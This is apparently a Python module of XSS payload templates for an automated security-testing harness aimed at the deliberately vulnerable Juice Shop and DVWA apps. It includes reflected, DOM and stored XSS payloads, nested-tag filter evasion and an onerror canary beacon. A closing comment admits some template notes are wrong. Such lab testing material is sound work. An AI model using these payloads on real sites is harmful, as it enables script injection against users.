"""XSS payload templates for Juice Shop and DVWA.

Every template sets a global DOM marker, ``window.__sentinelgate_xss__``, to
the per-detonation canary if the injected script actually executes. This is
the uniform ``dom_script_executed`` proof convention used across this whole
module: a Playwright-driven collector navigates to the affected page/URL,
waits briefly, then reads ``window.__sentinelgate_xss__`` back via
``page.evaluate()``. A canary-valued read-back is unambiguous proof of real
script execution in a real DOM context -- stronger and more automation-
friendly than relying on a blocking native ``alert()`` dialog (which
Playwright *can* also detect via its ``page.on("dialog")`` handler, but a
plain global-variable write avoids having to dismiss a blocking dialog at
all).

Where a template additionally performs an active exfiltration action
(``fetch``/``Image().src`` to a same-origin path), the canary is placed in
that path too, so a mitmproxy flow-log read (the same in-path mechanism
documented in sandbox/README.md Sec1 for agent-initiated traffic) can
independently corroborate the DOM proof -- these templates also assume the
headless browser's own traffic is routed through the same mitmproxy
instance fronting the target, which the agent runtime's browser-launch
configuration is responsible for wiring up.

Juice Shop is a client-rendered Angular SPA: its "DOM XSS"-class challenges
are triggered via a URL hash fragment (``#/search?q=...``), which a browser
never sends to the server at all (fragments are client-side only). The
``path_pattern``/``query_params_template`` fields on those templates are
still used, for structural consistency with every other template in this
library, to describe what a headless browser should *navigate to* -- not a
server-received query string. mitmproxy-based coverage-log correlation
therefore does not apply to those specific templates; Playwright's DOM
capture is their only telemetry channel. This is flagged explicitly in each
such template's ``notes``.

ASSUMPTION FLAGGED FOR LIVE VERIFICATION: the Juice Shop stored-XSS
template's endpoint (``POST /api/Feedbacks``) and field name (``comment``)
follow Juice Shop's documented Loopback/Sequelize-style generic REST CRUD
convention (``/api/<ModelName>``) and its publicly-documented "Server-side
XSS Protection" challenge; not independently re-verified against the pinned
v20.3.0 image's live API in this session.
"""

from ._shared import CANARY_PLACEHOLDER, PayloadTemplate, dom_variable_equals_canary

_C = CANARY_PLACEHOLDER
_DOM_MARKER = "__sentinelgate_xss__"

PAYLOADS: list[PayloadTemplate] = [
    # ------------------------------------------------------------------
    # Juice Shop
    # ------------------------------------------------------------------
    PayloadTemplate(
        name="juiceshop_dom_xss_search_iframe_javascript_uri",
        vuln_class="xss",
        technique="reflected_dom",
        http_method="GET",
        path_pattern="/#/search",
        applicable_targets=["juice-shop"],
        query_params_template={
            "q": '<iframe src="javascript:window.' + _DOM_MARKER + "='" + _C + '\'">'
        },
        success_criteria=dom_variable_equals_canary(
            _DOM_MARKER,
            "The canonical Juice Shop 'DOM XSS' challenge: an <iframe> "
            "with a javascript: URI src, reflected unsanitized into the "
            "Angular search results view, executes in a real DOM context.",
        ),
        cwe="CWE-79",
        description="Reflected/DOM-based XSS via the Angular search bar.",
        notes=(
            "Client-side hash-route navigation, never sent to the server "
            "as a real HTTP request -- see module docstring. Some modern "
            "Chromium versions have grown more restrictive about "
            "executing javascript: URIs in iframe src in certain "
            "contexts; if this specific template stops firing, the "
            "nested-tag-evasion sibling template below targets the same "
            "underlying sink via a different, non-iframe vector."
        ),
    ),
    PayloadTemplate(
        name="juiceshop_dom_xss_search_nested_tag_evasion",
        vuln_class="xss",
        technique="reflected_dom_filter_evasion",
        http_method="GET",
        path_pattern="/#/search",
        applicable_targets=["juice-shop"],
        query_params_template={
            "q": (
                "<<script>Foo</script>script>window."
                + _DOM_MARKER
                + "='"
                + _C
                + "'</<script>Foo</script>script>"
            )
        },
        success_criteria=dom_variable_equals_canary(
            _DOM_MARKER,
            "Juice Shop's 'Client-side XSS Protection' challenge: a "
            "nested, self-stripping tag pair (<<script>Foo</script>script>) "
            "survives a single-pass tag-stripping filter that removes the "
            "inner <script>...</script> once and leaves a reconstituted, "
            "live <script> tag behind.",
        ),
        cwe="CWE-79",
        description="Reflected/DOM XSS, client-side sanitizer bypass via nested-tag evasion.",
        notes="Same client-side-only delivery caveat as the iframe template above.",
    ),
    PayloadTemplate(
        name="juiceshop_stored_xss_feedback_nested_tag_evasion",
        vuln_class="xss",
        technique="stored",
        http_method="POST",
        path_pattern="/api/Feedbacks",
        applicable_targets=["juice-shop"],
        content_type="application/json",
        body_template=(
            '{"comment": "<<a>script>window.'
            + _DOM_MARKER
            + "='"
            + _C
            + '\'</<a>script>", "rating": 5}'
        ),
        success_criteria=dom_variable_equals_canary(
            _DOM_MARKER,
            "Juice Shop's 'Server-side XSS Protection' challenge: posting "
            "a nested-tag-evasion payload directly to the REST API "
            "bypasses the Angular UI's client-side sanitizer entirely "
            "(which only runs in the browser form, never on the server), "
            "and the server-side sanitizer fails to catch the same "
            "nested-tag trick, persisting the raw payload. Confirmation "
            "requires a SECOND Playwright step: navigate to wherever "
            "feedback/comments are rendered back (e.g. the landing-page "
            "feedback carousel) after this POST, then check the DOM "
            "marker -- this is a stored (two-phase) XSS, not reflected.",
            also_http_substring=_DOM_MARKER,
        ),
        cwe="CWE-79",
        description="Stored XSS via the product-feedback/comment API, bypassing server-side sanitization.",
        notes=(
            "Endpoint/field name assumption flagged in the module "
            "docstring -- confirm against the live v20.3.0 API before "
            "relying on this exact shape."
        ),
    ),
    # ------------------------------------------------------------------
    # DVWA
    # ------------------------------------------------------------------
    PayloadTemplate(
        name="dvwa_reflected_xss_script_tag",
        vuln_class="xss",
        technique="reflected",
        http_method="GET",
        path_pattern="/vulnerabilities/xss_r/",
        applicable_targets=["dvwa"],
        query_params_template={
            "name": "<script>window." + _DOM_MARKER + "='" + _C + "'</script>"
        },
        success_criteria=dom_variable_equals_canary(
            _DOM_MARKER,
            "DVWA's reflected-XSS module echoes the 'name' parameter "
            "directly into the page at low security with no encoding; "
            "the injected <script> tag executes and sets the DOM marker.",
            also_http_substring="<script>",
        ),
        cwe="CWE-79",
        description="Reflected XSS via DVWA's dedicated reflected-XSS module.",
        notes="Low security only -- medium/high apply regex-based filtering this exact payload would not survive.",
    ),
    PayloadTemplate(
        name="dvwa_reflected_xss_canary_beacon",
        vuln_class="xss",
        technique="reflected",
        http_method="GET",
        path_pattern="/vulnerabilities/xss_r/",
        applicable_targets=["dvwa"],
        query_params_template={
            "name": (
                "<img src=x onerror=\"window."
                + _DOM_MARKER
                + "='"
                + _C
                + "';fetch('/sg-canary/"
                + _C
                + "').catch(()=>{})\">"
            )
        },
        success_criteria=dom_variable_equals_canary(
            _DOM_MARKER,
            "An onerror-triggered handler both sets the DOM marker AND "
            "fires a same-origin beacon request to a conventionally-named "
            "path containing the canary -- the beacon is additionally "
            "observable in the mitmproxy flow log fronting this target "
            "(sandbox/README.md Sec1), independent of the Playwright DOM "
            "read, as a corroborating canary_exfiltrated signal.",
        ),
        cwe="CWE-79",
        description="Reflected XSS, canary-beacon exfiltration variant.",
        notes=(
            "The /sg-canary/<nonce> path is a convention, not a route "
            "DVWA itself serves -- the request is expected to 404, which "
            "is fine: the Verifier only needs to see that the request was "
            "*attempted* with the right canary in its path, via the proxy "
            "log, not that it succeeded."
        ),
    ),
    PayloadTemplate(
        name="dvwa_stored_xss_guestbook",
        vuln_class="xss",
        technique="stored",
        http_method="POST",
        path_pattern="/vulnerabilities/xss_s/",
        applicable_targets=["dvwa"],
        form_fields_template={
            "txtName": "sentinelgate",
            "mtxMessage": "<script>window." + _DOM_MARKER + "='" + _C + "'</script>",
            "btnSign": "Sign Guestbook",
        },
        success_criteria=dom_variable_equals_canary(
            _DOM_MARKER,
            "DVWA's stored-XSS guestbook persists and immediately "
            "re-renders every historical entry on every page load at low "
            "security, with no sanitization and no CSRF token required -- "
            "the injected <script> executes on the very next render of "
            "this same page.",
            also_http_substring="<script>",
        ),
        cwe="CWE-79",
        description="Stored XSS via DVWA's guestbook module.",
        notes="Low security only -- medium/high require a CSRF user_token this template does not supply.",
    ),
]
    # ------------------------------------------------------------------
    # Juice-Shop-challenge-mapping findings (2026-10-31) -- documentation
    # only, NO new templates added below. See evaluation/scorer.py's
    # module docstring for the full write-up (every claim here was
    # verified against the real juice-shop/juice-shop source at tag
    # v20.3.0 and/or live against the running pinned container). The
    # official literal XSS payload Juice Shop's own real checks below
    # scan for, verbatim, is:
    #   literal payload: <iframe src="javascript:alert(`xss`)">
    #
    # - juiceshop_dom_xss_search_nested_tag_evasion's own notes above
    #   claim it solves Juice Shop's 'Client-side XSS Protection'
    #   challenge (persistedXssUserChallenge). CONFIRMED WRONG (flagged
    #   here, not silently fixed): that challenge's real check
    #   (models/user.ts) is on the user's email field during
    #   registration/update, requiring the literal payload above as a
    #   substring -- an entirely different endpoint/field/payload
    #   shape, with no nested-tag evasion involved. No template in
    #   this file targets that real mechanism.
    # - juiceshop_stored_xss_feedback_nested_tag_evasion targets the
    #   right endpoint for persistedXssFeedbackChallenge
    #   (models/feedback.ts's comment field), but that challenge's
    #   real check also requires the literal payload above as a
    #   substring, which this template's nested-tag-evasion payload
    #   does not contain.
    # - juiceshop_dom_xss_search_iframe_javascript_uri and
    #   juiceshop_dom_xss_search_nested_tag_evasion both target the
    #   right endpoint for localXssChallenge, but that challenge's
    #   real check (confirmed from
    #   frontend/src/app/search-result/search-result.component.ts +
    #   lib/startup/registerWebsocketEvents.ts) is a websocket event
    #   the Angular frontend emits on every search, requiring the raw
    #   query string to contain the literal payload above -- not this
    #   library's canary-customized DOM-marker variant, and not
    #   observable via a plain HTTP response at all (needs a real
    #   browser/socket.io client).
    # - httpHeaderXssChallenge's real mechanism (GET /rest/saveLoginIp,
    #   True-Client-IP header, exact strict-equality match against the
    #   literal payload above) was precisely confirmed from
    #   routes/saveLoginIp.ts and live-tested by hand this session --
    #   but deliberately NOT added as a template here: this project's
    #   current sandbox/juice-shop/docker-compose.fragment.yml leaves
    #   challenges.safetyMode at its 'auto' default, which Juice
    #   Shop's own lib/utils.ts disables in Docker for every 'Danger
    #   Zone' challenge including this one (confirmed live: the
    #   literal header value came back sanitized to an empty string).
    #   A template would be inert in this environment as currently
    #   deployed; see evaluation/scorer.py for the exact request
    #   shape, ready to add back once that gap is fixed elsewhere.
    # - restfulXssChallenge, usernameXssChallenge, reflectedXssChallenge,
    #   and videoXssChallenge have no template in this file at all
    #   (the first three need a correct-but-currently-gated or multi-
    #   step mechanism; videoXssChallenge may have no live HTTP write
    #   surface in this version at all -- see evaluation/scorer.py for
    #   each).
